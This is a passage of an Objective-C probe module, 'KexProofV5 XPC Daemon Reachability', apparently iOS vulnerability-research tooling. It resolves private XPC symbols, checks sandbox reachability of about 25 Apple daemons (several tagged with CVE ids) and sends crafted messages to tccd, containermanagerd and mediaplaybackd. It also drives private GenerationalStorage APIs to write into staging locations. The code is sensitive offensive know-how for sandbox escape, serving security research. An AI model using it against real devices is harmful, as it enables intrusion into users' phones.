#import "KPXPCDaemonProbeModule.h"
#import "KPLog.h"
#import "KPSoftSymbols.h"
#import <UIKit/UIKit.h>
#import <Security/Security.h>
#import <dlfcn.h>
#import <objc/runtime.h>
#import <objc/message.h>
#import <fcntl.h>
#import <sys/file.h>
#import <sys/stat.h>
#ifndef UF_COMPRESSED
#define UF_COMPRESSED 0x00000020
#endif
#import <arpa/inet.h>
#import <sys/xattr.h>
#import <zlib.h>
#if __has_include(<sys/acl.h>)
#import <sys/acl.h>
#endif
#import <errno.h>
#import <unistd.h>

@interface NSObject (KPNSXPCShim)
+ (id)interfaceWithProtocol:(Protocol *)protocol;
- (instancetype)initWithMachServiceName:(NSString *)name options:(NSUInteger)options;
- (void)setRemoteObjectInterface:(id)interface;
- (id)remoteObjectInterface;
- (id)exportedInterface;
- (void)setInterruptionHandler:(void (^)(void))handler;
- (void)setInvalidationHandler:(void (^)(void))handler;
- (void)resume;
- (id)remoteObjectProxyWithErrorHandler:(void (^)(NSError *error))handler;
- (void)invalidate;
@end

#if __has_include(<xpc/xpc.h>)
#import <xpc/xpc.h>
#define KP_HAS_XPC 1
#else
#define KP_HAS_XPC 0
typedef void *xpc_object_t;
typedef void *xpc_type_t;
typedef xpc_object_t xpc_connection_t;
#endif

typedef xpc_connection_t (*KPXPCConnCreateFn)(const char *name, dispatch_queue_t targetq, uint64_t flags);
typedef xpc_connection_t (*KPXPCConnCreateFromEndpointFn)(xpc_object_t endpoint);
typedef void (*KPXPCConnSetHandlerFn)(xpc_connection_t conn, void (^handler)(xpc_object_t event));
typedef void (*KPXPCConnResumeFn)(xpc_connection_t conn);
typedef void (*KPXPCConnCancelFn)(xpc_connection_t conn);
typedef void (*KPXPCSendWithReplyFn)(xpc_connection_t conn, xpc_object_t msg, dispatch_queue_t q, void (^handler)(xpc_object_t reply));
typedef xpc_object_t (*KPXPCDictCreateFn)(const char *const *keys, const void *values, size_t count);
typedef void (*KPXPCDictSetStringFn)(xpc_object_t dict, const char *key, const char *val);
typedef void (*KPXPCDictSetInt64Fn)(xpc_object_t dict, const char *key, int64_t val);
typedef xpc_object_t (*KPXPCDictGetValueFn)(xpc_object_t dict, const char *key);
typedef int64_t (*KPXPCDictGetInt64Fn)(xpc_object_t dict, const char *key);
typedef xpc_type_t (*KPXPCGetTypeFn)(xpc_object_t obj);
typedef const char *(*KPXPCTypeGetNameFn)(xpc_type_t type);
typedef char *(*KPXPCCopyDescFn)(xpc_object_t obj);
typedef xpc_object_t (*KPXPCRetainFn)(xpc_object_t obj);
typedef void (*KPXPCReleaseFn)(xpc_object_t obj);

typedef struct {
    BOOL ready;
    KPXPCConnCreateFn create;
    KPXPCConnCreateFromEndpointFn createFromEndpoint;
    KPXPCConnSetHandlerFn setHandler;
    KPXPCConnResumeFn resume;
    KPXPCConnCancelFn cancel;
    KPXPCSendWithReplyFn sendWithReply;
    KPXPCDictCreateFn dictCreate;
    KPXPCDictSetStringFn dictSetString;
    KPXPCDictSetInt64Fn dictSetInt64;
    KPXPCDictGetValueFn dictGetValue;
    KPXPCDictGetInt64Fn dictGetInt64;
    KPXPCGetTypeFn getType;
    KPXPCTypeGetNameFn typeName;
    KPXPCCopyDescFn copyDesc;
    KPXPCRetainFn retain;
    KPXPCReleaseFn release;
} KPXPCAPI;

static const KPXPCAPI *KPGetXPCAPI(void) {
    static KPXPCAPI api;
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
        api.create = (KPXPCConnCreateFn)dlsym(RTLD_DEFAULT, "xpc_connection_create_mach_service");
        api.createFromEndpoint = (KPXPCConnCreateFromEndpointFn)dlsym(RTLD_DEFAULT, "xpc_connection_create_from_endpoint");
        api.setHandler = (KPXPCConnSetHandlerFn)dlsym(RTLD_DEFAULT, "xpc_connection_set_event_handler");
        api.resume = (KPXPCConnResumeFn)dlsym(RTLD_DEFAULT, "xpc_connection_resume");
        api.cancel = (KPXPCConnCancelFn)dlsym(RTLD_DEFAULT, "xpc_connection_cancel");
        api.sendWithReply = (KPXPCSendWithReplyFn)dlsym(RTLD_DEFAULT, "xpc_connection_send_message_with_reply");
        api.dictCreate = (KPXPCDictCreateFn)dlsym(RTLD_DEFAULT, "xpc_dictionary_create");
        api.dictSetString = (KPXPCDictSetStringFn)dlsym(RTLD_DEFAULT, "xpc_dictionary_set_string");
        api.dictSetInt64 = (KPXPCDictSetInt64Fn)dlsym(RTLD_DEFAULT, "xpc_dictionary_set_int64");
        api.dictGetValue = (KPXPCDictGetValueFn)dlsym(RTLD_DEFAULT, "xpc_dictionary_get_value");
        api.dictGetInt64 = (KPXPCDictGetInt64Fn)dlsym(RTLD_DEFAULT, "xpc_dictionary_get_int64");
        api.getType = (KPXPCGetTypeFn)dlsym(RTLD_DEFAULT, "xpc_get_type");
        api.typeName = (KPXPCTypeGetNameFn)dlsym(RTLD_DEFAULT, "xpc_type_get_name");
        api.copyDesc = (KPXPCCopyDescFn)dlsym(RTLD_DEFAULT, "xpc_copy_description");
        api.retain = (KPXPCRetainFn)dlsym(RTLD_DEFAULT, "xpc_retain");
        api.release = (KPXPCReleaseFn)dlsym(RTLD_DEFAULT, "xpc_release");
        api.ready = (api.create && api.setHandler && api.resume && api.cancel &&
                     api.sendWithReply && api.dictCreate && api.getType && api.typeName);
    });
    return &api;
}

@interface KPXPCDaemonProbeModule ()
@property (nonatomic, copy) NSString *identifier;
@property (nonatomic, copy) NSString *title;
@property (nonatomic, copy) NSString *subtitle;
@property (nonatomic, copy) NSString *icon;
@property (nonatomic, assign) KPTestSection section;
@end

@implementation KPXPCDaemonProbeModule

- (instancetype)init {
    self = [super init];
    if (self) {
        _identifier = @"v5.xpc.daemons";
        _title = @"XPC Daemon Reachability";
        _subtitle = @"27.2/27.2.1 diff Mach services + sb=0 full reply & schema checks";
        _icon = @"antenna.radiowaves.left.and.right";
        _section = KPTestSectionKernelProbes;
    }
    return self;
}

- (NSString *)formatReply:(xpc_object_t)reply api:(const KPXPCAPI *)xpc {
    if (!reply) return @"NULL_REPLY";
    xpc_type_t t = xpc->getType(reply);
    const char *tname = t ? xpc->typeName(t) : "unknown";
    char *desc = xpc->copyDesc ? xpc->copyDesc(reply) : NULL;
    NSString *dstr = desc ? [NSString stringWithUTF8String:desc] : @"";
    if (desc) free(desc);
    dstr = [[dstr stringByReplacingOccurrencesOfString:@"\n" withString:@" "]
            stringByReplacingOccurrencesOfString:@"\t" withString:@" "];
    while ([dstr containsString:@"  "]) {
        dstr = [dstr stringByReplacingOccurrencesOfString:@"  " withString:@" "];
    }
    dstr = [dstr stringByTrimmingCharactersInSet:NSCharacterSet.whitespaceCharacterSet];
    if (dstr.length > 600) {
        dstr = [[dstr substringToIndex:600] stringByAppendingString:@"..."];
    }
    return [NSString stringWithFormat:@"type=%s %@", tname ?: "?", dstr];
}

- (NSString *)sendDict:(xpc_object_t)msg onConn:(xpc_connection_t)conn timeoutMs:(int64_t)timeoutMs api:(const KPXPCAPI *)xpc onRawReply:(void (^ _Nullable)(xpc_object_t reply))onRawReply {
    if (!conn) return @"conn=NULL";

    __block NSString *replySummary = @"TIMEOUT";
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);

    xpc->setHandler(conn, ^(xpc_object_t event) {
        (void)event;
    });
    xpc->resume(conn);

    dispatch_queue_t rq = dispatch_queue_create("com.stealth.kexproofv5.xpc", DISPATCH_QUEUE_SERIAL);
    xpc->sendWithReply(conn, msg, rq, ^(xpc_object_t reply) {
        if (onRawReply && reply) onRawReply(reply);
        replySummary = [self formatReply:reply api:xpc];
        dispatch_semaphore_signal(sem);
    });

    dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, timeoutMs * NSEC_PER_MSEC));
    xpc->cancel(conn);
    return replySummary;
}

- (NSString *)sendDict:(xpc_object_t)msg toService:(const char *)name timeoutMs:(int64_t)timeoutMs api:(const KPXPCAPI *)xpc {
    xpc_connection_t conn = xpc->create(name, NULL, 0);
    return [self sendDict:msg onConn:conn timeoutMs:timeoutMs api:xpc onRawReply:nil];
}

- (NSString *)probeService:(const char *)name note:(const char *)note api:(const KPXPCAPI *)xpc {
    int sb = KPSandboxCheckSoft("mach-lookup", 2, name);
    xpc_object_t ping = xpc->dictCreate(NULL, NULL, 0);
    if (xpc->dictSetString) {
        xpc->dictSetString(ping, "kp_probe", "status");
    }
    NSString *reply = [self sendDict:ping toService:name timeoutMs:1200 api:xpc];
    return [NSString stringWithFormat:@"  %-48s sb=%d %@ (%s)\n", name, sb, reply, note];
}

- (NSString *)runReport {
    NSMutableString *report = [NSMutableString string];
    [report appendString:@"=== KexProofV5 · XPC Daemon Reachability (ipsw-diffs 27.0->27.2.1) ===\n"];
    [report appendFormat:@"iOS %@ uid=%d\n\n", UIDevice.currentDevice.systemVersion, getuid()];

    const KPXPCAPI *xpc = KPGetXPCAPI();
    if (!xpc->ready) {
        [report appendString:@"XPC symbols unavailable\nVERDICT: XPC_UNAVAILABLE\n"];
        return report;
    }

    [report appendString:@"--- Phase 1: Service Matrix (600-char full reply) ---\n"];
    struct { const char *name; const char *note; } services[] = {
        { "com.apple.revisiond", "Storage CVE-2026-112487 / revisiond.md" },
        { "com.apple.containermanagerd", "Container manager" },
        { "com.apple.linkd.registry", "AppIntents CVE-2026-112692 / 113963" },
        { "com.apple.linkd.extension", "AppIntents extension" },
        { "com.apple.coremedia.mediaplaybackd.bytestream.xpc", "CoreMedia ByteStream" },
        { "com.apple.aned", "Apple Neural Engine daemon" },
        { "com.apple.mobileassetd", "MobileAsset (27.2.1 updated)" },
        { "com.apple.fileproviderd", "FileProvider CVE-2026-113896" },
        { "com.apple.mediaanalysisd", "MediaAnalysis CVE-2026-113915" },
        { "com.apple.lsd.mapdb", "LaunchServices mapdb" },
        { "com.apple.securityd", "Security daemon" },
        { "com.apple.lsd.modifydb", "LaunchServices modifydb" },
        { "com.apple.CoreAuthentication.daemon", "LocalAuthentication daemon" },
        { "com.apple.tccd", "TCC daemon" },
        { "com.apple.nesessionmanager", "NetworkExtension session mgr" },
        { "com.apple.symptomsd", "Symptom diagnostics" },
        { "com.apple.analyticsd", "CoreAnalytics daemon" },
        { "com.apple.pasteboard.pasted", "Pasteboard daemon" },
        { "com.apple.CARenderServer", "QuartzCore render server" },
        { "com.apple.cache_delete", "CacheDelete daemon (27.2 container.md)" },
        { "com.apple.diagnosticd", "Diagnostic daemon" },
        { "com.apple.mediaremoted.xpc", "MediaRemote daemon" },
        { "com.apple.appledepthd", "AppleDepth daemon (27.2 container.md)" },
        { "com.apple.SharedWebCredentials", "SharedWebCredentials daemon" },
        { "com.apple.iconservices", "IconServices daemon" }
    };
    size_t count = sizeof(services) / sizeof(services[0]);
    for (size_t i = 0; i < count; i++) {
        [report appendString:[self probeService:services[i].name note:services[i].note api:xpc]];
    }

    [report appendString:@"\n--- Phase 2: sb=0 Schema, Sub-Endpoint & NSXPC Probes ---\n"];
    if (xpc->dictSetString && xpc->dictSetInt64) {
        xpc_object_t ma1 = xpc->dictCreate(NULL, NULL, 0);
        xpc->dictSetString(ma1, "messageType", "queryMetaData");
        xpc->dictSetString(ma1, "AssetType", "com.apple.MobileAsset.Font7");
        xpc->dictSetString(ma1, "clientName", "KexProofV5");
        [report appendFormat:@"  mobileassetd [queryMetaData] -> %@\n",
         [self sendDict:ma1 toService:"com.apple.mobileassetd" timeoutMs:1200 api:xpc]];

        xpc_object_t rev1 = xpc->dictCreate(NULL, NULL, 0);
        xpc->dictSetString(rev1, "command", "status");
        [report appendFormat:@"  revisiond [command=status] -> %@\n",
         [self sendDict:rev1 toService:"com.apple.revisiond" timeoutMs:1200 api:xpc]];

        xpc_object_t rev2 = xpc->dictCreate(NULL, NULL, 0);
        xpc->dictSetInt64(rev2, "GSMessageType", 0);
        [report appendFormat:@"  revisiond [GSMessageType=0] -> %@\n",
         [self sendDict:rev2 toService:"com.apple.revisiond" timeoutMs:1200 api:xpc]];

        for (int64_t cmd = 0; cmd <= 2; cmd++) {
            xpc_object_t mcm = xpc->dictCreate(NULL, NULL, 0);
            xpc->dictSetInt64(mcm, "Command", cmd);
            [report appendFormat:@"  containermanagerd [Command=%lld] -> %@\n", cmd,
             [self sendDict:mcm toService:"com.apple.containermanagerd" timeoutMs:1200 api:xpc]];
        }
        xpc_object_t mcmQ = xpc->dictCreate(NULL, NULL, 0);
        xpc->dictSetInt64(mcmQ, "Command", 0);
        xpc->dictSetInt64(mcmQ, "ContainerClass", 2);
        xpc->dictSetString(mcmQ, "Identifier", "com.stealth.kexproofv5.ZK3K3TZ6JR");
        xpc->dictSetInt64(mcmQ, "Flags", 0x100000000LL);
        [report appendFormat:@"  containermanagerd [QuerySelf] -> %@\n",
         [self sendDict:mcmQ toService:"com.apple.containermanagerd" timeoutMs:1200 api:xpc]];

        xpc_object_t cm1 = xpc->dictCreate(NULL, NULL, 0);
        xpc->dictSetString(cm1, "op", "ping");
        xpc_connection_t cmConn = xpc->create("com.apple.coremedia.mediaplaybackd.bytestream.xpc", NULL, 0);
        __block xpc_connection_t subConn = NULL;
        __block xpc_connection_t subConn2 = NULL;
        __block int64_t tok = -1;
        __block int64_t errRet = 0;
        __block NSString *epTypeStr = @"none";
        NSString *cmReply = [self sendDict:cm1 onConn:cmConn timeoutMs:1200 api:xpc onRawReply:^(xpc_object_t cmRaw) {
            if (xpc->dictGetValue && xpc->createFromEndpoint) {
                xpc_object_t gotEp = xpc->dictGetValue(cmRaw, ".ProcessStateMonitorEndpoint");
                tok = xpc->dictGetInt64 ? xpc->dictGetInt64(cmRaw, ".Token") : -1;
                errRet = xpc->dictGetInt64 ? xpc->dictGetInt64(cmRaw, ".ErrorReturn") : 0;
                const char *epType = (gotEp && xpc->getType) ? xpc->typeName(xpc->getType(gotEp)) : "none";
                epTypeStr = epType ? [NSString stringWithUTF8String:epType] : @"?";
                if (gotEp && epType && strcmp(epType, "endpoint") == 0) {
                    subConn = xpc->createFromEndpoint(gotEp);
                    subConn2 = xpc->createFromEndpoint(gotEp);
                }
            }
        }];
        [report appendFormat:@"  mediaplaybackd [op=ping] -> %@\n", cmReply];
        [report appendFormat:@"  mediaplaybackd parsed: token=%lld err=%lld epType=%@\n", tok, errRet, epTypeStr];
        if (subConn) {
            xpc_object_t subPing = xpc->dictCreate(NULL, NULL, 0);
            xpc->dictSetString(subPing, "kp_probe", "ping");
            NSString *subReply = [self sendDict:subPing onConn:subConn timeoutMs:1200 api:xpc onRawReply:nil];
            [report appendFormat:@"  mediaplaybackd subEndpoint [kp_probe=ping] -> %@\n", subReply];
        }
        if (subConn2) {
            xpc_object_t subMsg2 = xpc->dictCreate(NULL, NULL, 0);
            xpc->dictSetString(subMsg2, "MessageType", "Ping");
            if (tok >= 0) xpc->dictSetInt64(subMsg2, ".Token", tok);
            NSString *subReply2 = [self sendDict:subMsg2 onConn:subConn2 timeoutMs:1200 api:xpc onRawReply:nil];
            [report appendFormat:@"  mediaplaybackd subEndpoint [MessageType=Ping] -> %@\n", subReply2];
        }
        // Test fresh mediaplaybackd subEndpoint with MessageType=Ping FIRST (check single-accept vs message drop)
        xpc_object_t cm1b = xpc->dictCreate(NULL, NULL, 0);
        xpc->dictSetString(cm1b, "op", "ping");
        xpc_connection_t cmConnB = xpc->create("com.apple.coremedia.mediaplaybackd.bytestream.xpc", NULL, 0);
        __block xpc_connection_t freshSub = NULL;
        __block int64_t tokB = -1;
        [self sendDict:cm1b onConn:cmConnB timeoutMs:1200 api:xpc onRawReply:^(xpc_object_t cmRaw) {
            if (xpc->dictGetValue && xpc->createFromEndpoint) {
                xpc_object_t gotEp = xpc->dictGetValue(cmRaw, ".ProcessStateMonitorEndpoint");
                tokB = xpc->dictGetInt64 ? xpc->dictGetInt64(cmRaw, ".Token") : -1;
                const char *epType = (gotEp && xpc->getType) ? xpc->typeName(xpc->getType(gotEp)) : "none";
                if (gotEp && epType && strcmp(epType, "endpoint") == 0) {
                    freshSub = xpc->createFromEndpoint(gotEp);
                }
            }
        }];
        if (freshSub) {
            xpc_object_t fMsg = xpc->dictCreate(NULL, NULL, 0);
            xpc->dictSetString(fMsg, "MessageType", "Ping");
            if (tokB >= 0) xpc->dictSetInt64(fMsg, ".Token", tokB);
            NSString *fRep = [self sendDict:fMsg onConn:freshSub timeoutMs:1200 api:xpc onRawReply:nil];
            [report appendFormat:@"  mediaplaybackd freshSub [MessageType=Ping first] -> %@\n", fRep];
        }
        xpc_object_t cm2 = xpc->dictCreate(NULL, NULL, 0);
        xpc->dictSetString(cm2, "MessageType", "Ping");
        xpc->dictSetInt64(cm2, "PID", getpid());
        [report appendFormat:@"  mediaplaybackd [MessageType=Ping] -> %@\n",
         [self sendDict:cm2 toService:"com.apple.coremedia.mediaplaybackd.bytestream.xpc" timeoutMs:1200 api:xpc]];

        // FigXPC server schema probe: test dot-prefixed keys (.Operation, .Function, .Opcode, .ObjectID)
        const char *figKeys[] = { ".Operation", ".Function", ".Opcode", "Function", "Operation" };
        const char *figVals[] = { "Ping", "Create", "CopyProperty", "GetTypeID", "Version" };
        NSMutableArray<NSString *> *figProbeOut = [NSMutableArray array];
        for (size_t fi = 0; fi < sizeof(figKeys) / sizeof(figKeys[0]); fi++) {
            xpc_object_t fm = xpc->dictCreate(NULL, NULL, 0);
            xpc->dictSetString(fm, figKeys[fi], figVals[fi]);
            if (fi == 2) xpc->dictSetInt64(fm, ".Opcode", 0);
            xpc->dictSetInt64(fm, ".ObjectID", 1);
            NSString *fRep = [self sendDict:fm toService:"com.apple.coremedia.mediaplaybackd.bytestream.xpc" timeoutMs:800 api:xpc];
            [figProbeOut addObject:[NSString stringWithFormat:@"%s=%@", figKeys[fi], fRep]];
        }
        [report appendFormat:@"  mediaplaybackd figKeys: [%@]\n", [figProbeOut componentsJoinedByString:@" | "]];

        // Probe FigNSXPCConnection & FigXPCRemoteClient symbol provenance
        void *cmFw2 = dlopen("/System/Library/Frameworks/CoreMedia.framework/CoreMedia", RTLD_LAZY);
        void *mtFw2 = dlopen("/System/Library/Frameworks/MediaToolbox.framework/MediaToolbox", RTLD_LAZY);
        void *figRcSym = cmFw2 ? dlsym(cmFw2, "FigXPCRemoteClientCreate") : NULL;
        void *figBsSym = (cmFw2 ? dlsym(cmFw2, "FigByteStreamCreateRemote") : NULL) ?: (mtFw2 ? dlsym(mtFw2, "FigByteStreamCreateRemote") : NULL);
        Dl_info rcInfo = {0}, bsInfo = {0};
        if (figRcSym) dladdr(figRcSym, &rcInfo);
        if (figBsSym) dladdr(figBsSym, &bsInfo);
        [report appendFormat:@"  CoreMedia FigXPC dladdr: rc=%s(%p) bs=%s(%p) mt=%p\n",
         rcInfo.dli_fname ? strrchr(rcInfo.dli_fname, '/') ? strrchr(rcInfo.dli_fname, '/') + 1 : rcInfo.dli_fname : "none",
         figRcSym,
         bsInfo.dli_fname ? strrchr(bsInfo.dli_fname, '/') ? strrchr(bsInfo.dli_fname, '/') + 1 : bsInfo.dli_fname : "none",
         figBsSym, mtFw2];
        Class fnxCls = NSClassFromString(@"FigNSXPCConnection");
        if (fnxCls && [fnxCls instancesRespondToSelector:@selector(initWithMachServiceName:options:)]) {
            id fnx = [(id)[fnxCls alloc] initWithMachServiceName:@"com.apple.coremedia.mediaplaybackd.bytestream.xpc" options:0];
            SEL remIfSel = NSSelectorFromString(@"remoteObjectInterface");
            SEL expIfSel = NSSelectorFromString(@"exportedInterface");
            id fnxRem = (fnx && [fnx respondsToSelector:remIfSel]) ? ((id (*)(id, SEL))objc_msgSend)(fnx, remIfSel) : nil;
            id fnxExp = (fnx && [fnx respondsToSelector:expIfSel]) ? ((id (*)(id, SEL))objc_msgSend)(fnx, expIfSel) : nil;
            [report appendFormat:@"  FigNSXPCConnection(mediaplaybackd) init=%p cls=%@ remIf=%@ expIf=%@\n",
             (__bridge void *)fnx, fnx ? NSStringFromClass([fnx class]) : @"nil",
             fnxRem ? NSStringFromClass([fnxRem class]) : @"nil",
             fnxExp ? NSStringFromClass([fnxExp class]) : @"nil"];
            SEL invSel = NSSelectorFromString(@"invalidate");
            if (fnx && [fnx respondsToSelector:invSel]) {
                ((void (*)(id, SEL))[fnx methodForSelector:invSel])(fnx, invSel);
            }
        }

        xpc_object_t tccMsg = xpc->dictCreate(NULL, NULL, 0);
        xpc->dictSetString(tccMsg, "function", "TCCAccessCopyInformation");
        xpc->dictSetString(tccMsg, "service", "kTCCServicePhotos");
        [report appendFormat:@"  tccd [TCCAccessCopyInformation] -> %@\n",
         [self sendDict:tccMsg toService:"com.apple.tccd" timeoutMs:1200 api:xpc]];
    }

    void *gs = dlopen("/System/Library/PrivateFrameworks/GenerationalStorage.framework/GenerationalStorage", RTLD_LAZY);
    Class gsMgrCls = NSClassFromString(@"GSStorageManager");
    [report appendFormat:@"  GenerationalStorage.framework: %s (GSStorageManager=%p)\n",
     gs ? "LOADED" : "UNAVAILABLE", (__bridge void *)gsMgrCls];

    if (gs) {
        const char *gsPath = gsMgrCls ? class_getImageName(gsMgrCls) : "/System/Library/PrivateFrameworks/GenerationalStorage.framework/GenerationalStorage";
        unsigned int clsCount = 0;
        const char **clsNames = gsPath ? objc_copyClassNamesForImage(gsPath, &clsCount) : NULL;
        if (clsNames) {
            NSMutableArray<NSString *> *clsArr = [NSMutableArray array];
            for (unsigned int i = 0; i < clsCount && i < 24; i++) {
                [clsArr addObject:[NSString stringWithUTF8String:clsNames[i]]];
            }
            free(clsNames);
            [report appendFormat:@"  GS classes(%u): [%@]\n", clsCount, [clsArr componentsJoinedByString:@", "]];
        }

        unsigned int protoCount = 0;
        Protocol * __unsafe_unretained *protos = objc_copyProtocolList(&protoCount);
        NSMutableArray<NSString *> *gsProtos = [NSMutableArray array];
        if (protos) {
            for (unsigned int i = 0; i < protoCount && gsProtos.count < 20; i++) {
                const char *pn = protocol_getName(protos[i]);
                if (pn && (strncmp(pn, "GS", 2) == 0 || strstr(pn, "GSDaemon") != NULL || strstr(pn, "Revision") != NULL)) {
                    [gsProtos addObject:[NSString stringWithUTF8String:pn]];
                }
            }
            free(protos);
        }
        [report appendFormat:@"  GS protocols(%lu): [%@]\n",
         (unsigned long)gsProtos.count, [gsProtos componentsJoinedByString:@", "]];

        for (NSString *pName in @[@"GSProtocol", @"GSLibraryProtocol", @"GSAdditionStoring"]) {
            Protocol *p = NSProtocolFromString(pName);
            if (!p) continue;
            NSMutableArray<NSString *> *pm = [NSMutableArray array];
            for (int req = 1; req >= 0; req--) {
                unsigned int mdCnt = 0;
                struct objc_method_description *mds = protocol_copyMethodDescriptionList(p, req == 1, YES, &mdCnt);
                if (mds) {
                    for (unsigned int i = 0; i < mdCnt && pm.count < 16; i++) {
                        if (mds[i].name) [pm addObject:NSStringFromSelector(mds[i].name)];
                    }
                    free(mds);
                }
            }
            [report appendFormat:@"  %@ methods(%lu): [%@]\n",
             pName, (unsigned long)pm.count, [pm componentsJoinedByString:@", "]];
        }

        Class gsProxyCls = NSClassFromString(@"GSDaemonProxySync");
        if (gsProxyCls) {
            unsigned int pxCnt = 0;
            Method *pxMethods = class_copyMethodList(gsProxyCls, &pxCnt);
            NSMutableArray<NSString *> *pxNames = [NSMutableArray array];
            if (pxMethods) {
                for (unsigned int i = 0; i < pxCnt && i < 16; i++) {
                    [pxNames addObject:NSStringFromSelector(method_getName(pxMethods[i]))];
                }
                free(pxMethods);
            }
            [report appendFormat:@"  GSDaemonProxySync methods(%u): [%@]\n", pxCnt, [pxNames componentsJoinedByString:@", "]];
        }

        if (gsMgrCls) {
            unsigned int mCnt = 0;
            Method *methods = class_copyMethodList(gsMgrCls, &mCnt);
            NSMutableArray<NSString *> *mNames = [NSMutableArray array];
            if (methods) {
                for (unsigned int i = 0; i < mCnt && i < 20; i++) {
                    [mNames addObject:NSStringFromSelector(method_getName(methods[i]))];
                }
                free(methods);
            }
            [report appendFormat:@"  GSStorageManager methods(%u): [%@]\n", mCnt, [mNames componentsJoinedByString:@", "]];

            SEL mgrSel = NSSelectorFromString(@"manager");
            id mgr = nil;
            if ([gsMgrCls respondsToSelector:mgrSel]) {
                id (*fn)(id, SEL) = (id (*)(id, SEL))[gsMgrCls methodForSelector:mgrSel];
                mgr = fn(gsMgrCls, mgrSel);
            }
            NSURL *probeFile = [NSURL fileURLWithPath:[NSTemporaryDirectory() stringByAppendingPathComponent:@"kp5_gs_probe.txt"]];
            [@"gs_probe" writeToURL:probeFile atomically:YES encoding:NSUTF8StringEncoding error:nil];
            struct stat stPre = {0}, stPost = {0};
            stat(probeFile.fileSystemRepresentation, &stPre);

            SEL supSel = NSSelectorFromString(@"isPermanentStorageSupportedAtURL:error:");
            if (mgr && [mgr respondsToSelector:supSel]) {
                NSError *supErr = nil;
                BOOL (*sfn)(id, SEL, NSURL *, NSError **) = (BOOL (*)(id, SEL, NSURL *, NSError **))[mgr methodForSelector:supSel];
                BOOL supported = sfn(mgr, supSel, probeFile, &supErr);
                [report appendFormat:@"  GS isPermanentStorageSupported=%@ err=%@\n",
                 supported ? @"YES" : @"NO", supErr ? supErr.localizedDescription : @"none"];
            }
            SEL maySel = NSSelectorFromString(@"mayPermanentStorageBeSupportedAtURL:error:");
            if (mgr && [mgr respondsToSelector:maySel]) {
                NSError *mayErr = nil;
                BOOL (*mfn)(id, SEL, NSURL *, NSError **) = (BOOL (*)(id, SEL, NSURL *, NSError **))[mgr methodForSelector:maySel];
                BOOL maySup = mfn(mgr, maySel, probeFile, &mayErr);
                [report appendFormat:@"  GS mayPermanentStorageBeSupported=%@ err=%@\n",
                 maySup ? @"YES" : @"NO", mayErr ? mayErr.localizedDescription : @"none"];
            }
            SEL permSel = NSSelectorFromString(@"permanentStorageForItemAtURL:allocateIfNone:error:");
            if (mgr && [mgr respondsToSelector:permSel]) {
                NSError *permErr = nil;
                id (*pfn)(id, SEL, NSURL *, BOOL, NSError **) = (id (*)(id, SEL, NSURL *, BOOL, NSError **))[mgr methodForSelector:permSel];
                id store = pfn(mgr, permSel, probeFile, NO, &permErr);
                [report appendFormat:@"  GS permanentStorage(alloc=NO)=%@ err=%@\n",
                 store ? [store description] : @"nil", permErr ? permErr.localizedDescription : @"none"];

                NSError *allocErr = nil;
                id allocStore = pfn(mgr, permSel, probeFile, YES, &allocErr);
                stat(probeFile.fileSystemRepresentation, &stPost);
                [report appendFormat:@"  GS permanentStorage(alloc=YES)=%@ err=%@ flags=0x%x->0x%x ino=%llu\n",
                 allocStore ? [allocStore description] : @"nil",
                 allocErr ? allocErr.localizedDescription : @"none",
                 (unsigned)stPre.st_flags, (unsigned)stPost.st_flags,
                 (unsigned long long)stPost.st_ino];
                if (allocStore) {
                    SEL stageSel = NSSelectorFromString(@"stagingURLforCreatingAdditionWithError:");
                    if ([allocStore respondsToSelector:stageSel]) {
                        NSError *stErr = nil;
                        NSURL *(*stFn)(id, SEL, NSError **) = (NSURL *(*)(id, SEL, NSError **))[allocStore methodForSelector:stageSel];
                        NSURL *stURL = stFn(allocStore, stageSel, &stErr);
                        struct stat stDir = {0}, stStage = {0};
                        int lsStage = stURL ? lstat(stURL.fileSystemRepresentation, &stStage) : -1;
                        NSURL *stParent = stURL ? [stURL URLByDeletingLastPathComponent] : nil;
                        int lsParent = stParent ? lstat(stParent.fileSystemRepresentation, &stDir) : -1;
                        int accParent = stParent ? access(stParent.fileSystemRepresentation, R_OK | W_OK) : -1;
                        [report appendFormat:@"  GS stagingURL=%@ err=%@ lstat=%d(mode=0%o) parentLstat=%d(mode=0%o,uid=%u) rw=%d\n",
                         stURL ? stURL.path : @"nil", stErr ? stErr.localizedDescription : @"none",
                         lsStage, (unsigned)stStage.st_mode, lsParent, (unsigned)stDir.st_mode, (unsigned)stDir.st_uid, accParent];
                        if (stURL) {
                            if (S_ISDIR(stStage.st_mode)) {
                                NSURL *innerItem = [stURL URLByAppendingPathComponent:@"kp_item.txt"];
                                [@"addition_v10_dir_item" writeToURL:innerItem atomically:YES encoding:NSUTF8StringEncoding error:nil];
                            } else {
                                [@"addition_v1" writeToURL:stURL atomically:YES encoding:NSUTF8StringEncoding error:nil];
                            }
                            SEL createAddSel = NSSelectorFromString(@"createAdditionStagedAtURL:creationInfo:completionHandler:");
                            if ([allocStore respondsToSelector:createAddSel]) {
                                __block NSString *addDesc = @"TIMEOUT";
                                __block id createdAdd = nil;
                                dispatch_semaphore_t aSem = dispatch_semaphore_create(0);
                                void (*cFn)(id, SEL, NSURL *, NSDictionary *, void (^)(id, NSError *)) =
                                    (void (*)(id, SEL, NSURL *, NSDictionary *, void (^)(id, NSError *)))[allocStore methodForSelector:createAddSel];
                                NSDictionary *cInfo = @{
                                    @"kGSAdditionName": @"kp_add1",
                                    @"kGSAdditionNameSpace": @"com.apple.documentversions"
                                };
                                cFn(allocStore, createAddSel, stURL, cInfo, ^(id addObj, NSError *cErr) {
                                    createdAdd = addObj;
                                    addDesc = addObj ? [addObj description] : (cErr ? cErr.localizedDescription : @"nil");
                                    dispatch_semaphore_signal(aSem);
                                });
                                dispatch_semaphore_wait(aSem, dispatch_time(DISPATCH_TIME_NOW, 1200 * NSEC_PER_MSEC));
                                [report appendFormat:@"  GS createAddition=%@\n", addDesc];
                                if (createdAdd) {
                                    Class gsAddCls = [createdAdd class];
                                    unsigned int gaCnt = 0;
                                    Method *gaMethods = gsAddCls ? class_copyMethodList(gsAddCls, &gaCnt) : NULL;
                                    NSMutableArray<NSString *> *gaNames = [NSMutableArray array];
                                    if (gaMethods) {
                                        for (unsigned int gi = 0; gi < gaCnt && gi < 18; gi++) {
                                            [gaNames addObject:NSStringFromSelector(method_getName(gaMethods[gi]))];
                                        }
                                        free(gaMethods);
                                    }
                                    [report appendFormat:@"  GSAddition methods(%u): [%@]\n", gaCnt, [gaNames componentsJoinedByString:@", "]];

